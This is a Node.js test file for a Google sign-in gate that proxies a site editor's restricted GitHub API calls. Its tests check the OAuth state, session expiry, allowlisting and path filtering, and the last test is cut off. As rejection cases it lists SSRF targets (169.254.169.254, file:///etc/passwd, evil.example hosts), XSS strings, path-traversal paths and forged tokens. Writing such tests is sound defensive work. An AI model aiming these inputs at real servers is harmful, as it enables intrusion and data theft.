// The Google sign-in gate (server/gate.js): sign-in, sessions, what it lets
// through to GitHub, and — end to end with the real GitHubBackend against
// the fake GitHub — that the editor's name ends up on her work and her
// address never does.
//
//   node --test studio/test/gate.test.mjs
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { createHash, generateKeyPairSync, verify } from 'node:crypto';
import { createGate, parseEditors, plainName, readPrivateKey, formatMeta, parseMeta, DEFAULT_REPO, ROUTES, EDITABLE_FILES, EDITABLE_PREFIX } from '../server/gate.js';
import { REPO } from '../../site.config.js';
import { startFakeGitHub } from './fake-github.mjs';
import { GitHubBackend } from '../core/backends/github.js';

const ORIGIN = 'https://www.neoflix.care';
const VERIFIER = 'v'.repeat(43);
const challengeOf = (v) => createHash('sha256').update(v).digest('base64url');
const CHALLENGE = challengeOf(VERIFIER);
const HER = 'editor@gmail.com';
const ENV = {
  STUDIO_GOOGLE_CLIENT_ID: 'cid.apps.googleusercontent.com',
  STUDIO_GOOGLE_CLIENT_SECRET: 'google-secret',
  STUDIO_EDITORS: 'Editor@Gmail.com,  dev@example.com',
  STUDIO_SESSION_SECRET: 's'.repeat(40),
  STUDIO_GITHUB_TOKEN: 'ghp_servertoken',
};
const T0 = Date.parse('2026-12-01T10:00:00Z');
const DAYS = 86400 * 1000;
const R = '/repos/LennartvdM/Neoflix';

const b64 = (o) => Buffer.from(JSON.stringify(o)).toString('base64url');
const idToken = (claims) => `${b64({ alg: 'RS256' })}.${b64(claims)}.sig`;
const claimsFor = (over = {}) => ({ iss: 'https://accounts.google.com', aud: ENV.STUDIO_GOOGLE_CLIENT_ID, exp: T0 / 1000 + 3600, email: HER, email_verified: true, name: 'Ada Editor', ...over });
const rsa = () => generateKeyPairSync('rsa', { modulusLength: 2048, privateKeyEncoding: { type: 'pkcs1', format: 'pem' }, publicKeyEncoding: { type: 'spki', format: 'pem' } });

/** A fetch playing Google's token endpoint; anything else goes to `next`. */
function googleFetch({ claims = claimsFor(), status = 200, seen = [], says = { error: 'invalid_grant' } } = {}, next = null) {
  return async (url, init) => {
    if (String(url) === 'https://oauth2.googleapis.com/token') {
      seen.push(Object.fromEntries(new URLSearchParams(init.body)));
      return new Response(JSON.stringify(status === 200 ? { id_token: idToken(claims), access_token: 'ya29' } : says), { status });
    }
    if (next) return next(url, init);
    throw new Error(`unexpected fetch ${url}`);
  };
}

const get = (gate, path, init) => gate.handle(new Request(ORIGIN + path, init));
const post = (gate, path, body) => get(gate, path, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) });
const hashOf = (res) => Object.fromEntries(new URLSearchParams(new URL(res.headers.get('location'), ORIGIN).hash.slice(1)));
const stateOf = async (gate) => new URL((await get(gate, `/studio-api/google/start?c=${CHALLENGE}&r=1`)).headers.get('location')).searchParams.get('state');

/** start → (Google) → callback. Returns the fragment the Studio's tab receives. */
async function returnFromGoogle(gate, { code = 'code-1', tamper } = {}) {
  const start = await get(gate, `/studio-api/google/start?c=${CHALLENGE}&r=1`);
  assert.equal(start.status, 302);
  let state = new URL(start.headers.get('location')).searchParams.get('state');
  if (tamper) state = tamper(state);
  const cb = await get(gate, `/studio-api/google/callback?code=${code}&state=${encodeURIComponent(state)}`);
  assert.equal(cb.status, 302);
  assert.match(cb.headers.get('location'), /^\/studio\/\?signin=(ok|error)#studio-signin=/);
  return hashOf(cb);
}

/** The whole sign-in, as the Studio does it. → the session token. */
async function signIn(gate) {
  const back = await returnFromGoogle(gate);
  assert.equal(back['studio-signin'], 'ok');
  const res = await post(gate, '/studio-api/google/session', { handoff: back.handoff, verifier: VERIFIER });
  assert.equal(res.status, 200);
  return (await res.json()).session;
}

function setup({ env = ENV, claims, upstream } = {}) {
  let clock = T0;
  const seen = [];
  const calls = [];
  const fallback = async (url, init) => {
    calls.push({ url: String(url), method: init.method, headers: init.headers, body: init.body });
    return upstream ? upstream(url, init) : new Response('{}', { status: 200, headers: { 'content-type': 'application/json', etag: 'W/"e1"', 'x-ratelimit-remaining': '4999', 'set-cookie': 'nope=1' } });
  };
  const logged = [];
  const gate = createGate({ env, now: () => clock, fetch: googleFetch({ claims, seen }, fallback), log: (line) => logged.push(line) });
  return { gate, seen, calls, logged, tick: (ms) => (clock += ms), now: () => clock };
}

// =============================================================================
// configuration
// =============================================================================

test('it is enabled only when everything it needs is set and readable', async () => {
  const { gate } = setup();
  const res = await get(gate, '/studio-api/google/config');
  assert.deepEqual(await res.json(), { enabled: true, missing: [] });
  assert.equal(res.headers.get('x-robots-tag'), 'noindex, nofollow');
  assert.equal(res.headers.get('x-content-type-options'), 'nosniff');

  const bare = createGate({ env: {} });
  assert.equal(bare.enabled, false);
  assert.equal(bare.missing.length, 5);
  assert.deepEqual(createGate({ env: { ...ENV, STUDIO_SESSION_SECRET: 'too-short' } }).missing, ['STUDIO_SESSION_SECRET']);

  const { privateKey } = rsa();
  const app = { ...ENV, STUDIO_GITHUB_TOKEN: '', STUDIO_GITHUB_APP_ID: '1' };
  assert.equal(createGate({ env: { ...app, STUDIO_GITHUB_APP_PRIVATE_KEY: privateKey } }).enabled, true);
  // a mangled key is found here, not after she has signed in
  const mangled = createGate({ env: { ...app, STUDIO_GITHUB_APP_PRIVATE_KEY: privateKey.slice(0, 300) } });
  assert.equal(mangled.enabled, false);
  assert.match(mangled.missing[0], /STUDIO_GITHUB_APP_PRIVATE_KEY.*not a readable/);

  // values pasted with stray whitespace still work
  const padded = createGate({ env: Object.fromEntries(Object.entries(ENV).map(([k, v]) => [k, `  ${v}\n`])), now: () => T0, fetch: googleFetch() });
  assert.equal(padded.enabled, true);
  const u = new URL((await get(padded, `/studio-api/google/start?c=${CHALLENGE}`)).headers.get('location'));
  assert.equal(u.searchParams.get('client_id'), ENV.STUDIO_GOOGLE_CLIENT_ID);
});

test('editor lists and private keys are read forgivingly', () => {
  assert.deepEqual([...parseEditors(' A@x.com,b@Y.com\nc@z.com; not-an-address ').keys()], ['a@x.com', 'b@y.com', 'c@z.com']);
  assert.deepEqual([...parseEditors('a@x.com b@y.com')], [['a@x.com', null], ['b@y.com', null]], 'spaces still separate plain addresses');
  // an entry can say what the Studio calls its person
  assert.deepEqual([...parseEditors('Ada Lovelace <Ada@X.com>, dev@y.com;\n"Grace H." <g@z.com>, <bare@w.com>')], [['ada@x.com', 'Ada Lovelace'], ['dev@y.com', null], ['g@z.com', 'Grace H.'], ['bare@w.com', null]]);
  assert.equal(parseEditors('<script>alert(1)</script> <x@y.com>').get('x@y.com'), null, 'markup is not a name');
  // names from Google lose their titles; nothing is ever left empty
  for (const [from, to] of [['Dr. Ada Lovelace', 'Ada Lovelace'], ['dr Ada Lovelace', 'Ada Lovelace'], ['Prof. dr. Ada Lovelace', 'Ada Lovelace'], ['Ada Lovelace, PhD', 'Ada Lovelace'], ['Dr. Ada Lovelace MD', 'Ada Lovelace'], ['Drew Barry', 'Drew Barry'], ['Mira  Sen', 'Mira Sen'], ['Dr.', 'Dr.'], ['', '']]) {
    assert.equal(plainName(from), to, from);
  }
  const { privateKey } = rsa();
  for (const raw of [privateKey, privateKey.replace(/\n/g, '\\n'), Buffer.from(privateKey).toString('base64')]) {
    assert.equal(readPrivateKey(raw).asymmetricKeyType, 'rsa');
  }
  assert.equal(readPrivateKey(''), null);
});

test('the gate knows the same repository and files as the Studio', async () => {
  const config = readFileSync(new URL('../app/config.js', import.meta.url), 'utf8');
  assert.match(config, /repo: REPO,/, 'the Studio takes its repository from site.config.js, as the gate does');
  assert.equal(DEFAULT_REPO, `${REPO.owner}/${REPO.name}`);
  assert.equal(EDITABLE_PREFIX, `${/docsRoot:\s*'([^']+)'/.exec(config)[1]}/`);
  // What an editor may write besides the toolbox: pages' own content modules.
  // Never the list itself, the Studio, the build or the config; and of whose site
  // this is only what it says, not where it lives.
  assert.ok(EDITABLE_FILES.length);
  for (const f of EDITABLE_FILES) assert.match(f, /^website\/((pages|shared|travelling)\/[\w/.-]+\.jsx?|site\.config\.js)$/, `${f} can't be open to editors`);
  const { namesIn, onlyWords } = await import('../core/onlyWords.js');
  const IDENTITY = 'website/site.config.js';
  for (const name of ['REPO', 'SITE_URL', 'SITE_HOST', 'WORLD_MAP']) assert.ok(!namesIn(IDENTITY)?.includes(name), `${name} isn't a word`);
  const src = readFileSync(new URL('../../site.config.js', import.meta.url), 'utf8');
  assert.ok(!onlyWords(IDENTITY, src, src.replace(REPO.owner, 'someone-else')));
  for (const f of EDITABLE_FILES) assert.ok(!f.includes('..'), f);
});

test('the header format matches what github.js writes and reads', () => {
  const body = formatMeta({ path: 'a.md', quote: 'x --> <y>' }, 'Hello');
  assert.ok(!/<y>|-->\s*<y/.test(body.split('\n')[0].slice(4, -3)));
  assert.deepEqual(parseMeta(body), { meta: { path: 'a.md', quote: 'x --> <y>' }, text: 'Hello' });
  assert.deepEqual(parseMeta('no header'), { meta: {}, text: 'no header' });
});

// =============================================================================
// signing in
// =============================================================================

test('start sends her to Google with what Google needs', async () => {
  const { gate } = setup();
  const res = await get(gate, `/studio-api/google/start?c=${CHALLENGE}&r=1`);
  const u = new URL(res.headers.get('location'));
  assert.equal(u.origin + u.pathname, 'https://accounts.google.com/o/oauth2/v2/auth');
  assert.equal(u.searchParams.get('client_id'), ENV.STUDIO_GOOGLE_CLIENT_ID);
  assert.equal(u.searchParams.get('redirect_uri'), `${ORIGIN}/studio-api/google/callback`);
  assert.equal(u.searchParams.get('scope'), 'openid email profile');
  assert.equal(u.searchParams.get('response_type'), 'code');
  assert.equal(u.searchParams.get('prompt'), 'select_account');
  assert.equal(res.headers.get('set-cookie'), null);

  assert.equal(hashOf(await get(gate, '/studio-api/google/start?c=short')).reason, 'invalid');
  assert.equal(hashOf(await get(createGate({ env: {} }), `/studio-api/google/start?c=${CHALLENGE}`)).reason, 'not-configured');
});

test('a listed, verified Google account gets a session, handed over outside the URL', async () => {
  const { gate, seen } = setup();
  const back = await returnFromGoogle(gate);
  assert.equal(back['studio-signin'], 'ok');
  assert.equal(back.c, CHALLENGE);
  assert.equal(back.session, undefined, 'no session in the return address');
  assert.equal(seen.length, 1);
  assert.deepEqual(seen[0], { code: 'code-1', client_id: ENV.STUDIO_GOOGLE_CLIENT_ID, client_secret: 'google-secret', redirect_uri: `${ORIGIN}/studio-api/google/callback`, grant_type: 'authorization_code' });

  // what is in the address bar is not a credential
  const me = (token) => get(gate, '/studio-api/gate/user', { headers: { authorization: `Bearer ${token}` } });
  assert.equal((await me(back.handoff)).status, 401);
  assert.equal((await me(`nfs1.${back.handoff}`)).status, 401);

  const res = await post(gate, '/studio-api/google/session', { handoff: back.handoff, verifier: VERIFIER });
  assert.equal(res.status, 200);
  assert.equal(res.headers.get('cache-control'), 'no-store');
  const { session, remember, profile } = await res.json();
  assert.match(session, /^nfs1\./);
  assert.equal(remember, true);
  assert.deepEqual(profile, { name: 'Ada Editor', picture: null, hint: null });
  const user = await (await me(session)).json();
  assert.match(user.login, /^g-[0-9a-f]{12}$/, 'login is an opaque id, not her address');
  assert.deepEqual({ ...user, login: '' }, { login: '', email: HER, name: 'Ada Editor', avatar_url: null, type: 'User', studio_via: 'google', studio_role: 'admin', studio_publishes: true });
});

test('with the session comes a profile: her name, her picture as data, and an id for next time', async () => {
  const PIC = 'https://lh3.googleusercontent.com/a/ACg8ocK=s96-c';
  const jpeg = Buffer.from([0xff, 0xd8, 0xff, 0xe0, 1, 2, 3]);
  const asked = [];
  const cashIn = async ({ claims, upstream }) => {
    const { gate } = setup({ claims: claimsFor(claims), upstream });
    const back = await returnFromGoogle(gate);
    return (await (await post(gate, '/studio-api/google/session', { handoff: back.handoff, verifier: VERIFIER })).json()).profile;
  };
  const serve = (body, headers = { 'content-type': 'image/jpeg' }, status = 200) => async (url, init) => {
    asked.push({ url: String(url), redirect: init.redirect, auth: init.headers?.authorization });
    return new Response(body, { status, headers });
  };

  const profile = await cashIn({ claims: { sub: '108204268033311374519', picture: PIC }, upstream: serve(jpeg) });
  assert.deepEqual(profile, { name: 'Ada Editor', picture: `data:image/jpeg;base64,${jpeg.toString('base64')}`, hint: '108204268033311374519' });
  assert.deepEqual(asked, [{ url: 'https://lh3.googleusercontent.com/a/ACg8ocK=s128-c', redirect: 'error', auth: undefined }], 'asked for once, at avatar size, with no credential');

  // a picture is a nicety: anything off about it and she gets her initials
  const none = { name: 'Ada Editor', picture: null, hint: null };
  assert.deepEqual(await cashIn({ claims: {}, upstream: serve(jpeg) }), none);
  assert.deepEqual(await cashIn({ claims: { picture: PIC }, upstream: serve('<svg onload=alert(1)>', { 'content-type': 'image/svg+xml' }) }), none);
  assert.deepEqual(await cashIn({ claims: { picture: PIC }, upstream: serve('<html>', { 'content-type': 'text/html' }) }), none);
  assert.deepEqual(await cashIn({ claims: { picture: PIC }, upstream: serve(Buffer.alloc(61 * 1024), { 'content-type': 'image/png' }) }), none);
  assert.deepEqual(await cashIn({ claims: { picture: PIC }, upstream: serve('gone', { 'content-type': 'image/jpeg' }, 404) }), none);
  assert.deepEqual(
    await cashIn({
      claims: { picture: PIC },
      upstream: async () => {
        throw new Error('timed out');
      },
    }),
    none,
  );

  // and the server only ever fetches from Google's picture host
  asked.length = 0;
  for (const picture of ['http://lh3.googleusercontent.com/a/x', 'https://169.254.169.254/latest/meta-data', 'https://evil.example/googleusercontent.com/x', 'https://googleusercontent.com.evil.example/x', 'https://user@lh3.googleusercontent.com/x', 'file:///etc/passwd', 42]) {
    assert.deepEqual(await cashIn({ claims: { picture }, upstream: serve(jpeg) }), none, String(picture));
  }
  assert.deepEqual(asked, [], 'nothing was fetched');
  // an id that isn't Google's kind of id is not passed on
  assert.equal((await cashIn({ claims: { sub: 'x@y' }, upstream: serve(jpeg) })).hint, null);
});

test('someone this device knows skips Google’s account chooser', async () => {
  const { gate } = setup();
  const to = async (h) => new URL((await get(gate, `/studio-api/google/start?c=${CHALLENGE}&r=1&h=${encodeURIComponent(h)}`)).headers.get('location')).searchParams;
  const known = await to('108204268033311374519');
  assert.equal(known.get('login_hint'), '108204268033311374519');
  assert.equal(known.get('prompt'), null);
  // anything else — an address, markup, nonsense — is dropped, and she chooses
  for (const h of ['editor@gmail.com', '12', '1'.repeat(41), '<script>', '108204268033311374519&prompt=none']) {
    const q = await to(h);
    assert.equal(q.get('login_hint'), null, h);
    assert.equal(q.get('prompt'), 'select_account', h);
  }
});

test('she is called what the developer set, else her Google name without titles', async () => {
  const called = async ({ env = ENV, claims }) => {
    const { gate } = setup({ env, claims: claimsFor(claims) });
    const session = await signIn(gate);
    return (await (await get(gate, '/studio-api/gate/user', { headers: { authorization: `Bearer ${session}` } })).json()).name;
  };
  assert.equal(await called({ claims: { name: 'Dr. Ada Editor' } }), 'Ada Editor');
  assert.equal(await called({ claims: { name: 'Prof. dr. Ada Editor, PhD' } }), 'Ada Editor');
  assert.equal(await called({ claims: { name: undefined, given_name: 'Ada' } }), 'Ada');
  assert.equal(await called({ claims: { name: undefined } }), 'editor');
  const named = { ...ENV, STUDIO_EDITORS: 'Ada <Editor@Gmail.com>, dev@example.com' };
  assert.equal(await called({ env: named, claims: { name: 'Dr. A. B. Editor' } }), 'Ada', 'the name set for her wins over Google’s');
});

test('the handoff is worth nothing without the tab that started the sign-in', async () => {
  const { gate, tick } = setup();
  const { handoff } = await returnFromGoogle(gate);
  const cash = async (body) => {
    const res = await post(gate, '/studio-api/google/session', body);
    return { status: res.status, ...(await res.json()) };
  };
  assert.deepEqual(await cash({ handoff }), { status: 400, reason: 'window' });
  assert.deepEqual(await cash({ handoff, verifier: 'w'.repeat(43) }), { status: 400, reason: 'window' });
  assert.deepEqual(await cash({ handoff, verifier: CHALLENGE }), { status: 400, reason: 'window' }, 'the challenge (which is in the URL) is not the verifier');
  assert.deepEqual(await cash({ handoff: `${handoff.slice(0, -3)}xyz`, verifier: VERIFIER }), { status: 400, reason: 'invalid' });
  assert.deepEqual(await cash({}), { status: 400, reason: 'invalid' });
  assert.equal((await get(gate, '/studio-api/google/session', { method: 'POST', body: 'not json' })).status, 400);
  // a state token is not a handoff
  assert.deepEqual(await cash({ handoff: await stateOf(gate), verifier: VERIFIER }), { status: 400, reason: 'invalid' });

  // taken off the list between Google's answer and the exchange
  const without = createGate({ env: { ...ENV, STUDIO_EDITORS: 'dev@example.com' }, now: () => T0, fetch: googleFetch() });
  const r = await post(without, '/studio-api/google/session', { handoff, verifier: VERIFIER });
  assert.deepEqual(await r.json(), { reason: 'not-allowed' });

  tick(3 * 60 * 1000);
  assert.deepEqual(await cash({ handoff, verifier: VERIFIER }), { status: 400, reason: 'expired' });
});

test('everyone else is turned away, with a reason the Studio can word', async () => {
  const cases = [
    [{ claims: claimsFor({ email: 'stranger@gmail.com' }) }, 'not-allowed'],
    [{ claims: claimsFor({ email_verified: false }) }, 'unverified'],
    [{ claims: claimsFor({ email_verified: undefined }) }, 'unverified'],
    [{ claims: claimsFor({ email_verified: 'true' }) }, 'unverified'],
    [{ claims: claimsFor({ aud: 'someone-elses-client' }) }, 'google'],
    [{ claims: claimsFor({ iss: 'https://evil.example' }) }, 'google'],
    [{ claims: claimsFor({ exp: T0 / 1000 - 3600 }) }, 'google'],
  ];
  for (const [opts, reason] of cases) {
    const back = await returnFromGoogle(setup(opts).gate);
    assert.equal(back['studio-signin'], 'error', reason);
    assert.equal(back.reason, reason);
    assert.equal(back.handoff, undefined);
    assert.equal(back.c, CHALLENGE);
  }
  assert.equal((await returnFromGoogle(setup({ claims: claimsFor({ email: 'stranger@gmail.com' }) }).gate)).email, 'stranger@gmail.com');

  // Google said no, or the token exchange failed
  const { gate } = setup();
  assert.equal(hashOf(await get(gate, `/studio-api/google/callback?error=access_denied&state=${encodeURIComponent(await stateOf(gate))}`)).reason, 'cancelled');
  const failing = createGate({ env: ENV, now: () => T0, fetch: googleFetch({ status: 400 }), log: () => {} });
  assert.equal(hashOf(await get(failing, `/studio-api/google/callback?code=c&state=${encodeURIComponent(await stateOf(failing))}`)).reason, 'google');
});

test('when Google lets the sign-in down, the log and the door say at which step and why', async () => {
  const SECRET_CODE = '4/0AbCdEf-the-one-time-code';
  const attempt = async (google, query = `code=${encodeURIComponent(SECRET_CODE)}`) => {
    const logged = [];
    const gate = createGate({ env: ENV, now: () => T0, fetch: typeof google === 'function' ? google : googleFetch(google), log: (l) => logged.push(l) });
    const res = await get(gate, `/studio-api/google/callback?${query}&state=${encodeURIComponent(await stateOf(gate))}`);
    return { back: hashOf(res), logged, location: res.headers.get('location') };
  };
  const cases = [
    [{ status: 401, says: { error: 'invalid_client', error_description: 'Unauthorized' } }, 'invalid_client', /at the token exchange: invalid_client \(HTTP 401, Unauthorized\)/],
    [{ status: 400, says: { error: 'redirect_uri_mismatch', error_description: 'Bad Request' } }, 'redirect_uri_mismatch', /redirect_uri_mismatch \(HTTP 400, Bad Request\)/],
    [{ status: 400, says: { error: 'invalid_grant', error_description: 'Malformed auth code.' } }, 'invalid_grant', /invalid_grant \(HTTP 400, Malformed auth code.\)/],
    [{ status: 500, says: { error: '<b>Call 555 0100</b>' } }, 'other', /at the token exchange: other \(HTTP 500\)/],
    [{ status: 200, claims: claimsFor({ aud: 'someone-elses-client' }) }, 'wrong_audience', /checking Google’s answer: wrong_audience/],
    [{ status: 200, claims: claimsFor({ iss: 'https://evil.example' }) }, 'wrong_issuer', /wrong_issuer/],
    [{ status: 200, claims: claimsFor({ exp: T0 / 1000 - 3600 }) }, 'stale_token', /stale_token/],
    [async () => { throw Object.assign(new TypeError('fetch failed'), { cause: { code: 'ENOTFOUND' } }); }, 'unreachable', /at the token exchange: unreachable \(ENOTFOUND\)/],
    [async () => new Response('<html>502</html>', { status: 502 }), 'other', /other \(HTTP 502\)/],
    [async () => new Response('{"access_token":"ya29"}', { status: 200 }), 'no_id_token', /no_id_token \(HTTP 200\)/],
  ];
  for (const [google, why, line] of cases) {
    const { back, logged } = await attempt(google);
    assert.deepEqual({ ...back }, { 'studio-signin': 'error', reason: 'google', why, c: CHALLENGE }, why);
    assert.equal(logged.length, 1, why);
    assert.match(logged[0], /^\[studio-gate\] Google sign-in failed at /);
    assert.match(logged[0], line);
    // never the one-time code, the secret, a token or an address
    for (const secret of [SECRET_CODE, ENV.STUDIO_GOOGLE_CLIENT_SECRET, ENV.STUDIO_SESSION_SECRET, 'ya29', HER]) assert.ok(!logged[0].includes(secret), `${why}: leaked ${secret}`);
  }
  // Google's own error page sent her back (anything but "she cancelled")
  const said = await attempt({}, 'error=org_internal&error_description=' + encodeURIComponent('Only <internal> users; token=abcdefghijklmnopqrstuvwxyz0123456789'));
  assert.equal(said.back.why, 'org_internal');
  assert.match(said.logged[0], /at Google’s sign-in page: org_internal \(Only internal users token\)/); // the long run of characters is dropped
  // ...and what Google sent in the query is not carried into her address bar
  assert.match(said.location, /^\/studio\/\?signin=error#/);
  assert.ok(!said.location.includes('org_internal&error_description'));
  // a normal refusal and a success are nobody's error: nothing is logged
  for (const opts of [{ claims: claimsFor({ email: 'stranger@gmail.com' }) }, {}]) {
    const t = setup(opts);
    await returnFromGoogle(t.gate);
    assert.deepEqual(t.logged, []);
  }
});

test('the OAuth state cannot be forged, swapped or reused late', async () => {
  const forged = await returnFromGoogle(setup().gate, { tamper: (s) => `${b64({ typ: 'state', c: CHALLENGE, exp: 9e9 })}.${s.split('.')[1]}` });
  assert.equal(forged.reason, 'invalid');
  assert.equal(forged.c, undefined); // nothing from a forged state is echoed
  assert.equal((await returnFromGoogle(setup().gate, { tamper: () => 'garbage' })).reason, 'invalid');

  const { gate, tick } = setup();
  const state = await stateOf(gate);
  tick(11 * 60 * 1000);
  assert.equal(hashOf(await get(gate, `/studio-api/google/callback?code=c&state=${encodeURIComponent(state)}`)).reason, 'expired');

  // another deployment's state (other secret) is just invalid
  const other = createGate({ env: { ...ENV, STUDIO_SESSION_SECRET: 'o'.repeat(40) }, now: () => T0, fetch: googleFetch() });
  assert.equal(hashOf(await get(setup().gate, `/studio-api/google/callback?code=c&state=${encodeURIComponent(await stateOf(other))}`)).reason, 'invalid');
});

// =============================================================================
// the session
// =============================================================================

test('a session lasts a month from the last visit and can be withdrawn', async () => {
  const { gate, tick } = setup();
  const session = await signIn(gate);
  const me = (token) => get(gate, '/studio-api/gate/user', { headers: { authorization: `Bearer ${token}` } });

  assert.equal((await me(session)).headers.get('x-studio-session'), null); // fresh: no renewal yet
  tick(2 * DAYS);
  const renewed = (await me(session)).headers.get('x-studio-session');
  assert.ok(renewed && renewed !== session);
  tick(29 * DAYS); // 31 days after sign-in, 29 after renewal
  assert.equal((await me(session)).status, 401);
  assert.equal((await me(renewed)).status, 200);

  assert.equal((await get(gate, '/studio-api/gate/user')).status, 401);
  assert.equal((await me('ghp_a-github-token')).status, 401);
  assert.equal((await me(`${renewed.slice(0, -2)}xx`)).status, 401);
  const [, body, sig] = /^nfs1\.([^.]+)\.(.+)$/.exec(renewed);
  const raised = b64({ ...JSON.parse(Buffer.from(body, 'base64url')), email: 'dev@example.com' });
  assert.equal((await me(`nfs1.${raised}.${sig}`)).status, 401);

  // taken off the list: her token stops working
  const without = createGate({ env: { ...ENV, STUDIO_EDITORS: 'dev@example.com' }, now: () => T0 + 31 * DAYS, fetch: googleFetch() });
  const res = await get(without, '/studio-api/gate/user', { headers: { authorization: `Bearer ${renewed}` } });
  assert.equal(res.status, 401);
  assert.match((await res.json()).message, /no longer on the Studio's list/);
});

test('however often it is renewed, a session ends 90 days after the Google sign-in', async () => {
  const { gate, tick } = setup();
  let session = await signIn(gate);
  const me = (token) => get(gate, '/studio-api/gate/user', { headers: { authorization: `Bearer ${token}` } });
  for (let day = 0; day < 85; day += 5) {
    tick(5 * DAYS);
    const res = await me(session);
    assert.equal(res.status, 200, `still in on day ${day + 5}`);
    session = res.headers.get('x-studio-session') || session;
  }
  tick(6 * DAYS); // day 91, last renewed on day 85
  assert.equal((await me(session)).status, 401);
});

// =============================================================================
// what gets through
// =============================================================================

test('only the Studio’s own calls on its own repository get through', async () => {
  // (What a branch may move to is asked of GitHub first; the next test is about that.)
  const { gate, calls } = setup();
  const session = await signIn(gate);
  const call = (method, path, body) =>
    get(gate, `/studio-api/gate${path}`, { method, headers: { authorization: `Bearer ${session}`, 'content-type': 'application/json' }, body: body === undefined ? undefined : JSON.stringify(body) });
  const sha = 'a'.repeat(40);
  const refused = [
    ['GET', '/user/repos'],
    ['GET', '/repos/LennartvdM/other-repo'],
    ['GET', '/repos/someone/Neoflix/contents/a.md'],
    ['PATCH', R, { private: true }],
    ['DELETE', R],
    ['GET', `${R}/hooks`],
    ['PUT', `${R}/collaborators/x`, {}],
    ['GET', `${R}/actions/secrets`],
    ['POST', `${R}/contents/a.md`, {}],
    // branches: only the Studio's own, never forced
    ['DELETE', `${R}/git/refs/heads/main`],
    ['PATCH', `${R}/git/refs/heads/main`, { sha, force: true }],
    ['POST', `${R}/git/refs`, { ref: 'refs/tags/v1', sha }],
    ['POST', `${R}/git/refs`, { ref: 'refs/heads/release', sha }],
    ['POST', `${R}/pulls`, { title: 't', head: 'someone:main', base: 'main' }],
    ['POST', `${R}/merges`, { base: 'main', head: 'studio/x' }],
    // paths: resolved, then checked; encoded separators never pass
    ['GET', `${R}/contents/../../../user`],
    ['DELETE', `${R}/git/refs/heads/studio/%2e%2e/main`],
    ['DELETE', `${R}/git/refs/heads/studio/..%2fmain`],
    ['DELETE', `${R}/git/refs/heads/studio/..%2Fmain`],
    ['GET', `${R}/contents/a%5c..%5cb`],
    // files: only what the Studio edits, only on top of the current tree
    ['POST', `${R}/git/trees`, { tree: [{ path: 'docs-content/a.md', mode: '100644', type: 'blob', sha }] }],
    ['POST', `${R}/git/trees`, { base_tree: sha, tree: [{ path: 'netlify.toml', mode: '100644', type: 'blob', sha }] }],
    ['POST', `${R}/git/trees`, { base_tree: sha, tree: [{ path: 'build.sh', mode: '100755', type: 'blob', sha }] }],
    ['POST', `${R}/git/trees`, { base_tree: sha, tree: [{ path: 'website/studio/server/gate.js', mode: '100644', type: 'blob', sha }] }],
    ['POST', `${R}/git/trees`, { base_tree: sha, tree: [{ path: '.github/workflows/build.yml', mode: '100644', type: 'blob', sha }] }],
    ['POST', `${R}/git/trees`, { base_tree: sha, tree: [{ path: 'docs-content/../netlify.toml', mode: '100644', type: 'blob', sha }] }],
    ['POST', `${R}/git/trees`, { base_tree: sha, tree: [{ path: '/docs-content/a.md', mode: '100644', type: 'blob', sha }] }],
    ['POST', `${R}/git/trees`, { base_tree: sha, tree: [{ path: 'docs-content/a.md', mode: '100644', type: 'blob', sha }, { mode: '100644', type: 'blob', sha }] }],
    ['POST', `${R}/git/trees`, { base_tree: sha, tree: 'everything' }],
    // a paper's PDF, and only that: one level deep, plain name, .pdf
    ...['website/public/index.html', 'website/public/papers/a.js', 'website/public/papers/sub/a.pdf', 'website/public/papers/../a.pdf', 'website/public/papers/A.PDF', 'website/public/papers/.pdf', 'website/public/papers/neoflix-publications.zip', 'website/public/a.pdf'].map((path) => ['POST', `${R}/git/trees`, { base_tree: sha, tree: [{ path, mode: '100644', type: 'blob', sha }] }]),
  ];
  for (const [m, p, b] of refused) {
    const res = await call(m, p, b);
    assert.ok(res.status === 403, `${m} ${p} ${JSON.stringify(b ?? '')} → ${res.status}`);
    assert.equal(res.headers.get('x-content-type-options'), 'nosniff');
  }
  assert.equal(calls.length, 0, 'nothing refused reached GitHub');

  const res = await get(gate, `/studio-api/gate${R}/contents/docs-content/a%20b.md?ref=studio%2Fx`, {
    headers: { authorization: `Bearer ${session}`, 'if-none-match': 'W/"e0"', cookie: 'x=1' },
  });
  assert.equal(res.status, 200);
  assert.equal(calls.length, 1);
  assert.equal(calls[0].url, `https://api.github.com${R}/contents/docs-content/a%20b.md?ref=studio%2Fx`);
  assert.equal(calls[0].headers.authorization, 'Bearer ghp_servertoken');
  assert.equal(calls[0].headers['if-none-match'], 'W/"e0"');
  assert.equal(calls[0].headers.cookie, undefined);
  assert.equal(res.headers.get('etag'), 'W/"e1"');
  assert.equal(res.headers.get('x-ratelimit-remaining'), '4999');
  assert.equal(res.headers.get('set-cookie'), null);
  assert.equal(res.headers.get('x-robots-tag'), 'noindex, nofollow');

  // what the Studio does do
  const allowed = [
    ['DELETE', `${R}/git/refs/heads/studio/old-change`],
    ['GET', `${R}/git/matching-refs/heads/studio`],
    ['POST', `${R}/git/trees`, { base_tree: sha, tree: [
      { path: 'docs-content/level-1/a b.md', mode: '100644', type: 'blob', sha },
      { path: 'website/public/papers/narrative-review-frontiers-2022.pdf', mode: '100644', type: 'blob', sha },
      { path: 'docs-content/.gitbook/assets/photo.jpg', mode: '100644', type: 'blob', sha },
      { path: 'docs-content/old.md', mode: '100644', type: 'blob', sha: null },
      { path: 'website/pages/home/content.js', mode: '100644', type: 'blob', sha },
    ] }],
  ];
  for (const [m, p, b] of allowed) assert.equal((await call(m, p, b)).status, 200, `${m} ${p}`);

  // resolving a thread or editing a change request can't carry anything else along
  calls.length = 0;
  await call('PATCH', `${R}/issues/7`, { state: 'closed', body: 'rewritten', title: 'x', labels: [] });
  assert.deepEqual(JSON.parse(calls.at(-1).body), { state: 'closed' });
  await call('PATCH', `${R}/pulls/7`, { title: 'New title', base: 'release', maintainer_can_modify: true });
  assert.deepEqual(JSON.parse(calls.at(-1).body), { title: 'New title' });

  // file contents go through byte for byte
  const blob = '{ "content":"aGk=",   "encoding" : "base64" }';
  await get(gate, `/studio-api/gate${R}/git/blobs`, { method: 'POST', headers: { authorization: `Bearer ${session}`, 'content-type': 'application/json' }, body: blob });
  assert.equal(Buffer.from(calls.at(-1).body).toString(), blob);
});

test('live brought into a change request by hand: judged by what it makes of the live site', async (t) => {
  const HOME = 'website/pages/home/content.js';
